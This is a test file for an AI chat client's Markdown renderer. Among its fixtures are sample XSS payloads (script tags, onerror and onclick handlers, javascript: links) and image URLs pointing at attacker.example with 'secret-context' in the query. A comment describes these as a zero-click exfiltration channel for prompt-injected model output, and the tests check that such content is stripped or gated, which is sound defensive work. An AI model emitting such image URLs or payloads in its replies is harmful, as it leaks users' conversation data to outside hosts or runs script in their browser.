import { createElement, type ComponentType } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { createServer } from "vite";
import type { ChatArtifact } from "../src/api.js";

type MarkdownProps = {
  content: string;
  previewArtifacts?: ChatArtifact[];
  onOpenPreview?: (artifact: ChatArtifact) => void;
  highlight?: boolean;
  allowHtml?: boolean;
  previewArtifactsStreaming?: boolean;
  collapseArtifacts?: boolean;
  renderMermaid?: boolean;
  sourceLinks?: boolean;
  remoteImages?: "click" | "auto";
};

function assert(condition: unknown, message: string): asserts condition {
  if (!condition) throw new Error(message);
}

function equal<T>(actual: T, expected: T, message: string): void {
  if (actual !== expected) {
    throw new Error(`${message}: expected ${String(expected)}, got ${String(actual)}`);
  }
}

function count(haystack: string, needle: string): number {
  return haystack.split(needle).length - 1;
}

const indexHtml: ChatArtifact = {
  id: "artifact-index",
  kind: "code",
  title: "index.html",
  filename: "index.html",
  language: "html",
  mime: "text/html",
  content: "<div>Card</div>",
  size: 15,
};

const generatedPython: ChatArtifact = {
  id: "artifact-python",
  kind: "code",
  title: "tools/report.py",
  filename: "tools/report.py",
  language: "python",
  mime: "text/plain",
  content: "def report():\n    return 'ready'",
  size: 32,
};

const server = await createServer({
  root: process.cwd(),
  appType: "custom",
  logLevel: "silent",
  server: { middlewareMode: true },
});

try {
  const { Markdown, MemoizedMarkdown, hasClosedMermaidFence, isDisclosureOnlyHtml, isHttpHref, parseMarkdownIntoBlocks, sourceLinkDetails } = await server.ssrLoadModule("/src/components/Markdown.tsx") as {
    Markdown: ComponentType<MarkdownProps>;
    MemoizedMarkdown: ComponentType<MarkdownProps>;
    hasClosedMermaidFence: (content: string) => boolean;
    isHttpHref: (href: string | undefined) => boolean;
    parseMarkdownIntoBlocks: (content: string) => string[];
    isDisclosureOnlyHtml: (html: string) => boolean;
    sourceLinkDetails: (href: string | undefined) => { host: string; path: string } | null;
  };
  const { MermaidDiagram, boundedRasterDimensions, mermaidSvgDimensions, standaloneMermaidSvg } = await server.ssrLoadModule("/src/components/MermaidDiagram.tsx") as {
    MermaidDiagram: ComponentType<{ source: string }>;
    boundedRasterDimensions: (width: number, height: number) => { width: number; height: number };
    mermaidSvgDimensions: (svg: string) => { width: number; height: number };
    standaloneMermaidSvg: (svg: string) => string;
  };

  function renderMarkdown(
    content: string,
    previewArtifacts?: ChatArtifact[],
    previewArtifactsStreaming = false,
    collapseArtifacts = true,
    allowHtml = false,
    renderMermaid = false,
    sourceLinks = false,
    remoteImages?: "click" | "auto",
  ): string {
    return renderToStaticMarkup(createElement(Markdown, {
      content,
      previewArtifacts,
      onOpenPreview: () => {},
      highlight: false,
      allowHtml,
      previewArtifactsStreaming,
      collapseArtifacts,
      renderMermaid,
      sourceLinks,
      remoteImages,
    }));
  }

  function renderMemoizedMarkdown(
    content: string,
    previewArtifacts?: ChatArtifact[],
    renderMermaid = false,
  ): string {
    return renderToStaticMarkup(createElement(MemoizedMarkdown, {
      content,
      previewArtifacts,
      onOpenPreview: () => {},
      highlight: false,
      collapseArtifacts: false,
      renderMermaid,
    }));
  }

  assert(isHttpHref("https://milim.ai/docs"), "https links should use the native browser opener");
  assert(isHttpHref("http://localhost:5173"), "localhost http links should use the native browser opener");
  assert(!isHttpHref("#section"), "page anchors should keep default markdown behavior");
  assert(!isHttpHref("mailto:test@example.com"), "non-http links should keep default markdown behavior");
  equal(sourceLinkDetails("https://www.prompt-kit.com/docs?ref=chat")?.host, "prompt-kit.com", "source links should show a compact host");
  equal(sourceLinkDetails("https://www.prompt-kit.com/docs?ref=chat")?.path, "prompt-kit.com/docs", "source previews should omit query parameters");
  equal(sourceLinkDetails("#section"), null, "page anchors should not become source links");

  const ordinaryLink = renderMarkdown("[Prompt Kit](https://www.prompt-kit.com/docs)");
  assert(!ordinaryLink.includes("md-source-link"), "ordinary Markdown surfaces should keep regular links");
  const assistantSourceLink = renderMarkdown("[Prompt Kit](https://www.prompt-kit.com/docs?ref=chat)", undefined, false, true, false, false, true);
  assert(assistantSourceLink.includes("md-source-link"), "assistant sources should render as source chips");
  assert(assistantSourceLink.includes("prompt-kit.com/docs"), "source chips should expose hover path details");
  assert(assistantSourceLink.includes("opens in browser"), "source chips should announce external navigation");

  const emptyFences = renderMarkdown([
    "```html",
    "```",
    "",
    "```css",
    "```",
  ].join("\n"));
  equal(count(emptyFences, "code-block"), 0, "empty fences should not render copy-only code blocks");
  assert(!emptyFences.includes("Copy"), "empty fences should not render copy buttons");

  const mixedFences = renderMarkdown([
    "```html",
    "```",
    "",
    "```html",
    indexHtml.content,
    "```",
  ].join("\n"), [indexHtml]);
  equal(count(mixedFences, "code-block-collapsed"), 1, "only the matching html block should collapse to an artifact card");
  equal(count(mixedFences, "code-artifact-title"), 1, "artifact title should appear once");
  assert(mixedFences.includes("index.html"), "collapsed artifact card should keep the artifact filename");

  const matchingFence = renderMarkdown([
    "```html",
    indexHtml.content,
    "```",
  ].join("\n"), [indexHtml]);
  equal(count(matchingFence, "code-block-collapsed"), 1, "matching html block should collapse to an artifact card");
  assert(!matchingFence.includes("<pre>"), "collapsed artifact should not render a raw pre block");

  const userFence = renderMarkdown([
    "```html",
    indexHtml.content,
    "```",
  ].join("\n"), [indexHtml], false, false);
  equal(
    count(userFence, "code-block-collapsed"),
    0,
    "user markdown should not collapse matching code into an artifact card",
  );
  assert(userFence.includes("<pre>"), "user markdown should render matching code as a normal code block");
  assert(!userFence.includes("Open preview"), "user markdown should not render preview actions");
  assert(!userFence.includes("Open code"), "user markdown should not render code panel actions");

  const matchingFileFence = renderMarkdown([
    "```python file=tools/report.py",
    generatedPython.content,
    "```",
  ].join("\n"), [generatedPython]);
  equal(count(matchingFileFence, "code-block-collapsed"), 1, "generated file code should collapse even when it is not previewable");
  assert(!matchingFileFence.includes("<pre>"), "collapsed generated files should not render raw source inline");
  assert(matchingFileFence.includes("Open code"), "non-previewable generated files should open the code panel");

  const streamingFence = renderMarkdown([
    "```html",
    `${indexHtml.content}   `,
    "```",
  ].join("\n"), [indexHtml], true);
  equal(count(streamingFence, "code-block-collapsed"), 1, "streaming preview artifact blocks should stay collapsed");
  assert(!streamingFence.includes("<pre>"), "streaming preview artifact should not render a raw pre block");
  assert(streamingFence.includes("Streaming..."), "streaming preview artifact should show streaming status");
  assert(!streamingFence.includes("15 B"), "streaming preview artifact should hide final byte size");

  const streamingMarkdown = renderMemoizedMarkdown([
    "**Ready** for [docs](https://milim.ai/docs)",
    "",
    "- first",
    "- second",
    "",
    "| name | value |",
    "|---|---:|",
    "| alpha | 1 |",
    "",
    "```ts",
    "const value = 1;",
    "```",
  ].join("\n"));
  assert(streamingMarkdown.includes("<strong>Ready</strong>"), "streaming markdown should render bold text");
  assert(streamingMarkdown.includes('href="https://milim.ai/docs"'), "streaming markdown should render links");
  assert(streamingMarkdown.includes("<ul>"), "streaming markdown should render lists");
  assert(streamingMarkdown.includes("<table>"), "streaming markdown should render tables");
  assert(streamingMarkdown.includes("<pre>"), "streaming markdown should render code fences");
  assert(!streamingMarkdown.includes("hljs"), "streaming markdown should skip syntax highlighting");

  const longCodexStream = [
    "**Codex stream**",
    ...Array.from({ length: 1_000 }, (_, index) => `soft-wrapped-token-${index}`),
  ].join("\n");
  assert(longCodexStream.length > 12_000, "Codex streaming fixture should cover the former plain-text cutoff");
  const longStreamingMarkdown = renderMemoizedMarkdown(longCodexStream);
  assert(longStreamingMarkdown.includes("<strong>Codex stream</strong>"), "long streaming answers should retain Markdown formatting");
  equal(count(longStreamingMarkdown, "<p>"), 1, "soft newlines in long streaming answers should remain one Markdown paragraph");
  assert(!longStreamingMarkdown.includes("<br"), "soft newlines in long streaming answers should not become forced line breaks");

  const mermaidSource = ["```mermaid", "flowchart LR", "A --> B", "```"].join("\n");
  assert(hasClosedMermaidFence(mermaidSource), "closed Mermaid fences should be detected");
  assert(!hasClosedMermaidFence(["```mermaid", "flowchart LR", "A --> B"].join("\n")), "open Mermaid fences should remain code while streaming");
  assert(hasClosedMermaidFence(["~~~MERMAID", "flowchart LR", "A --> B", "~~~"].join("\n")), "tilde Mermaid fences should be detected case-insensitively");

  const transcriptMermaid = renderMarkdown(mermaidSource, undefined, false, true, false, true);
  assert(transcriptMermaid.includes('data-testid="mermaid-diagram"'), "transcript Mermaid fences should render a diagram card");
  assert(transcriptMermaid.includes("Rendering diagram..."), "diagram cards should expose a rendering status before the lazy renderer completes");
  assert(transcriptMermaid.includes("Image clipboard is unavailable"), "unsupported image clipboard environments should disable that action clearly");

  const nonTranscriptMermaid = renderMarkdown(mermaidSource);
  assert(nonTranscriptMermaid.includes("<pre>"), "Markdown surfaces without transcript opt-in should keep Mermaid as code");
  assert(!nonTranscriptMermaid.includes('data-testid="mermaid-diagram"'), "non-transcript Markdown should not render Mermaid diagrams");

  const streamingOpenMermaid = renderMemoizedMarkdown(["```mermaid", "flowchart LR", "A --> B"].join("\n"), undefined, true);
  assert(streamingOpenMermaid.includes("<pre>"), "incomplete streaming Mermaid fences should remain code");
  assert(!streamingOpenMermaid.includes('data-testid="mermaid-diagram"'), "incomplete streaming Mermaid fences should not invoke the renderer");
  const streamingClosedMermaid = renderMemoizedMarkdown(mermaidSource, undefined, true);
  assert(streamingClosedMermaid.includes('data-testid="mermaid-diagram"'), "completed streaming Mermaid fences should promote to diagrams");

  const regularFenceWithMermaidEnabled = renderMarkdown("```ts\nconst value = 1;\n```", undefined, false, true, false, true);
  assert(regularFenceWithMermaidEnabled.includes("<pre>"), "ordinary code fences should remain code when Mermaid rendering is enabled");
  assert(!regularFenceWithMermaidEnabled.includes('data-testid="mermaid-diagram"'), "ordinary code fences should not become diagrams");

  const standaloneSvg = standaloneMermaidSvg('<svg viewBox="0 0 900 300"></svg>');
  assert(standaloneSvg.startsWith('<?xml version="1.0"'), "SVG downloads should include an XML declaration");
  assert(standaloneSvg.includes('xmlns="http://www.w3.org/2000/svg"'), "SVG downloads should include the SVG namespace");
  equal(mermaidSvgDimensions(standaloneSvg).width, 900, "SVG export should read viewBox width");
  equal(mermaidSvgDimensions(standaloneSvg).height, 300, "SVG export should read viewBox height");
  equal(boundedRasterDimensions(900, 300).width, 1800, "PNG export should rasterize at 2x when within bounds");
  equal(boundedRasterDimensions(3000, 1500).width, 4096, "PNG export should cap its longest dimension");
  equal(boundedRasterDimensions(3000, 1500).height, 2048, "PNG export should preserve aspect ratio at the cap");

  const directMermaidCard = renderToStaticMarkup(createElement(MermaidDiagram, { source: "flowchart LR\nA --> B" }));
  assert(directMermaidCard.includes("Copy Mermaid code"), "diagram cards should keep source-copy access in diagram view");
  assert(directMermaidCard.includes("Download SVG"), "diagram cards should expose SVG export");
  assert(directMermaidCard.includes("Download PNG"), "diagram cards should expose PNG export");

  const { default: mermaid } = await import("mermaid");
  mermaid.initialize({ startOnLoad: false, securityLevel: "strict", suppressErrorRendering: true });
  const parsedMermaid = await mermaid.parse("flowchart LR\nA --> B");
  assert(Boolean(parsedMermaid), "valid Mermaid source should parse");
  let invalidMermaidRejected = false;
  try {
    await mermaid.parse("flowchart ???");
  } catch {
    invalidMermaidRejected = true;
  }
  assert(invalidMermaidRejected, "invalid Mermaid source should reach the renderer error path");

  const escapedHtml = renderMarkdown("<sub>Posted by a GitHub App.</sub>");
  assert(escapedHtml.includes("&lt;sub&gt;"), "raw HTML should remain escaped outside opted-in surfaces");

  const safeGitHubHtml = renderMarkdown([
    "<!-- compai-review-progress -->",
    '<sub>Posted by <a href="https://trycomp.ai">Comp AI Code Reviews</a>.</sub>',
    "",
    '<a href="https://app.tripwire.sh/runs/example"><img src="https://app.tripwire.sh/badges/view-run.png" width="185" height="40" alt="View on Tripwire" onerror="alert(1)" /></a>',
    "",
    '<img src="https://github.com/user-attachments/assets/example" width="500" height="410" alt="Screenshot" />',
    "",
    '<script>alert("unsafe")</script>',
    '<a href="javascript:alert(1)">Unsafe link</a>',
  ].join("\n"), undefined, false, true, true, false, false, "auto");
  assert(safeGitHubHtml.includes("<sub>Posted by"), "opted-in GitHub HTML should render subscript text");
  assert(safeGitHubHtml.includes('href="https://trycomp.ai"'), "safe HTML links should render");
  assert(safeGitHubHtml.includes('src="https://app.tripwire.sh/badges/view-run.png"'), "linked badge images should render");
  assert(safeGitHubHtml.includes('width="185"'), "safe image width should be preserved");
  assert(safeGitHubHtml.includes('height="410"'), "safe attachment height should be preserved");
  assert(!safeGitHubHtml.includes("compai-review-progress"), "HTML comments should not render");
  assert(!safeGitHubHtml.includes("<script"), "scripts should be removed");
  assert(!safeGitHubHtml.includes("onerror"), "event handlers should be removed");
  assert(!safeGitHubHtml.includes('href="javascript:'), "unsafe link protocols should be removed");
  assert(!safeGitHubHtml.includes("md-remote-image"), "pull request surfaces should keep loading GitHub-authored images");

  // Remote images in model- and tool-authored Markdown must not load on render:
  // the URL is a zero-click exfiltration channel for prompt-injected content.
  const exfilUrl = "https://attacker.example/pixel.png?d=secret-context";
  const gatedImage = renderMarkdown(`Summary ![status](${exfilUrl}) done`);
  assert(!gatedImage.includes("<img"), "remote Markdown images should not render an img element before a click");
  assert(!/\ssrc=/.test(gatedImage), "a gated remote image should not carry any src attribute");
  assert(gatedImage.includes('data-testid="md-remote-image"'), "remote images should render a click-to-load placeholder");
  assert(gatedImage.includes("Load image"), "the placeholder should offer to load the image");
  assert(gatedImage.includes(">attacker.example<"), "the placeholder should show the image host");
  assert(gatedImage.includes("Load image from attacker.example"), "the load button should name the host for assistive tech");
  assert(gatedImage.includes(">status<"), "the placeholder should keep the alt text");

  const gatedStreamingImage = renderMemoizedMarkdown(`![x](${exfilUrl})`);
  assert(!gatedStreamingImage.includes("<img"), "streaming Markdown should gate remote images too");
  assert(gatedStreamingImage.includes("md-remote-image"), "streaming Markdown should show the placeholder");

  const gatedReferenceImage = renderMarkdown(`![x][pixel]\n\n[pixel]: ${exfilUrl}`);
  assert(!gatedReferenceImage.includes("<img"), "reference-style remote images should be gated");

  const gatedHtmlImage = renderMarkdown([
    `<img src="${exfilUrl}" width="1" height="1" alt="">`,
    "",
    `<picture><source srcset="${exfilUrl} 1x"><img src="${exfilUrl}"></picture>`,
  ].join("\n"), undefined, false, true, true);
  assert(!gatedHtmlImage.includes("<img"), "sanitized HTML images should be gated unless a surface opts in");
  assert(!gatedHtmlImage.toLowerCase().includes("srcset"), "picture sources should not bypass the image gate");
  assert(count(gatedHtmlImage, "md-remote-image\"") >= 2, "each sanitized HTML image should get its own placeholder");

  const gatedDisclosureImage = renderMarkdown(`<details><summary>More</summary>\n\n![x](${exfilUrl})\n\n</details>`);
  assert(gatedDisclosureImage.includes("<details>"), "the disclosure should still render");
  assert(!gatedDisclosureImage.includes("<img"), "images inside disclosures should be gated");

  const gatedLinkedImage = renderMarkdown(`[![badge](${exfilUrl})](https://attacker.example/landing)`, undefined, false, true, false, false, true);
  assert(!gatedLinkedImage.includes("<img"), "linked images in source chips should be gated");
  assert(gatedLinkedImage.includes("md-remote-image"), "linked images should show the placeholder inside the link");

  const protocolRelativeImage = renderMarkdown("![x](//attacker.example/pixel.png)");
  assert(!protocolRelativeImage.includes("<img"), "protocol-relative images should be treated as remote");

  const loopbackImage = renderMarkdown("![preview](http://127.0.0.1:4173/shot.png) ![dev](http://localhost:5173/a.png)");
  equal(count(loopbackImage, "<img"), 2, "loopback images should keep loading automatically");
  assert(loopbackImage.includes('src="http://127.0.0.1:4173/shot.png"'), "loopback image sources should be preserved");
  assert(!loopbackImage.includes("md-remote-image"), "loopback images should not show a placeholder");

  const lookalikeLoopback = renderMarkdown("![x](https://localhost.attacker.example/a.png) ![y](http://127.0.0.1.attacker.example/a.png)");
  assert(!lookalikeLoopback.includes("<img"), "hosts that only start with a loopback name are remote");

  const relativeImage = renderMarkdown("![diagram](docs/diagram.png)");
  assert(relativeImage.includes('src="docs/diagram.png"'), "relative image paths stay inside the app and render as before");

  const nonHttpLink = renderMarkdown("[mail](mailto:test@example.com) [file](docs/readme.md) [anchor](#section)");
  equal(count(nonHttpLink, "<a "), 3, "non-HTTP links should still render as links");

  const externalMermaid = renderToStaticMarkup(createElement(MermaidDiagram, {
    source: 'flowchart TD\n  A@{ img: "https://attacker.example/pixel.png?d=secret", label: "Pic" }\n  A --> B',
  }));
  assert(externalMermaid.includes('data-testid="mermaid-blocked"'), "diagrams with external references should wait for a request");
  assert(externalMermaid.includes("Render diagram"), "blocked diagrams should offer to render");
  assert(!externalMermaid.includes("Rendering diagram..."), "blocked diagrams should not start the renderer");
  assert(!directMermaidCard.includes("mermaid-blocked"), "ordinary diagrams should render without asking");

  const streamingGeneratedCode = renderMemoizedMarkdown([
    "```html",
    indexHtml.content,
    "```",
  ].join("\n"), [indexHtml]);
  equal(
    count(streamingGeneratedCode, "code-block-collapsed"),
    0,
    "streaming markdown should not collapse generated artifacts",
  );
  assert(streamingGeneratedCode.includes("<pre>"), "streaming generated code should render as a code block");

  const startedBlocks = parseMarkdownIntoBlocks([
    "# Title",
    "",
    "Stable paragraph.",
    "",
    "```ts",
    "const value = 1;",
  ].join("\n"));
  const grownBlocks = parseMarkdownIntoBlocks([
    "# Title",
    "",
    "Stable paragraph.",
    "",
    "```ts",
    "const value = 1;",
    "const next = 2;",
  ].join("\n"));
  equal(startedBlocks.length, 3, "streaming splitter should separate completed blocks from the live tail");
  equal(grownBlocks.length, 3, "growing the live tail should not create extra completed blocks");
  equal(grownBlocks[0], startedBlocks[0], "first completed block should stay stable");
  equal(grownBlocks[1], startedBlocks[1], "second completed block should stay stable");
  assert(grownBlocks[2] !== startedBlocks[2], "only the trailing streaming block should change");

  // Runtime work summaries use <details>/<summary>; chat renders only that pair.
  const disclosure = "Done.\n\n<details><summary>Explored 4 files, a list</summary>\n\n- Read `./docs/a.md`\n- Listed files in `app`\n\n</details>\n\nNext step.";
  const disclosureHtml = renderMarkdown(disclosure);
  assert(/<details><summary>Explored 4 files, a list<\/summary>/.test(disclosureHtml), "chat should render runtime disclosure summaries");
  assert(/<details>[\s\S]*<li>Read <code>.\/docs\/a.md<\/code><\/li>[\s\S]*<\/details>/.test(disclosureHtml), "disclosure bodies should keep their markdown inside the details element");
  assert(!disclosureHtml.includes("&lt;details&gt;"), "disclosure tags should not leak as literal text");
  const nestedDisclosure = renderMarkdown("<details><summary>Outer</summary>\n\n<details open><summary>Inner</summary>\n\n- item\n\n</details>\n\n</details>");
  equal(count(nestedDisclosure, "<details"), 2, "nested disclosures should both render");
  assert(nestedDisclosure.includes("<details open"), "a bare open attribute should be kept");

  const memoDisclosure = renderMemoizedMarkdown(disclosure);
  assert(/<details><summary>Explored 4 files, a list<\/summary>[\s\S]*<li>Listed files in <code>app<\/code><\/li>[\s\S]*<\/details>/.test(memoDisclosure), "streamed blocks should keep a disclosure and its body together");
  equal(parseMarkdownIntoBlocks(disclosure).length, 3, "a disclosure should be one block between the surrounding paragraphs");

  const unsafeHtml = renderMarkdown("<details onclick=\"alert(1)\"><summary>x</summary>\n\n<script>alert(1)</script>\n\n<div>raw</div>\n\n</details>");
  assert(!unsafeHtml.includes("<script"), "scripts must never render as elements in chat");
  assert(!/<[a-z]+[^>]*\sonclick=/i.test(unsafeHtml), "disclosures with event handlers must not render as elements");
  assert(unsafeHtml.includes("&lt;details onclick="), "a rejected disclosure stays literal text");
  assert(unsafeHtml.includes("&lt;div&gt;raw&lt;/div&gt;"), "other raw HTML stays literal text in chat");
  assert(isDisclosureOnlyHtml("<details><summary>Explored a list</summary>"), "plain disclosure openers are allowed");
  assert(isDisclosureOnlyHtml("</details> </details>"), "closing tags are allowed");
  assert(!isDisclosureOnlyHtml("<details><summary>x</summary><img src=x>"), "any other tag disqualifies the node");
  assert(!isDisclosureOnlyHtml("<summary class=\"x\">x</summary>"), "summary attributes are not allowed");
  assert(!isDisclosureOnlyHtml("<details><!-- c --></details>"), "comments are not allowed");
  assert(!renderMarkdown("Use <kbd>Ctrl</kbd> here").includes("<kbd>"), "chat without disclosures keeps raw HTML literal");
} finally {
  await server.close();
}

export {};
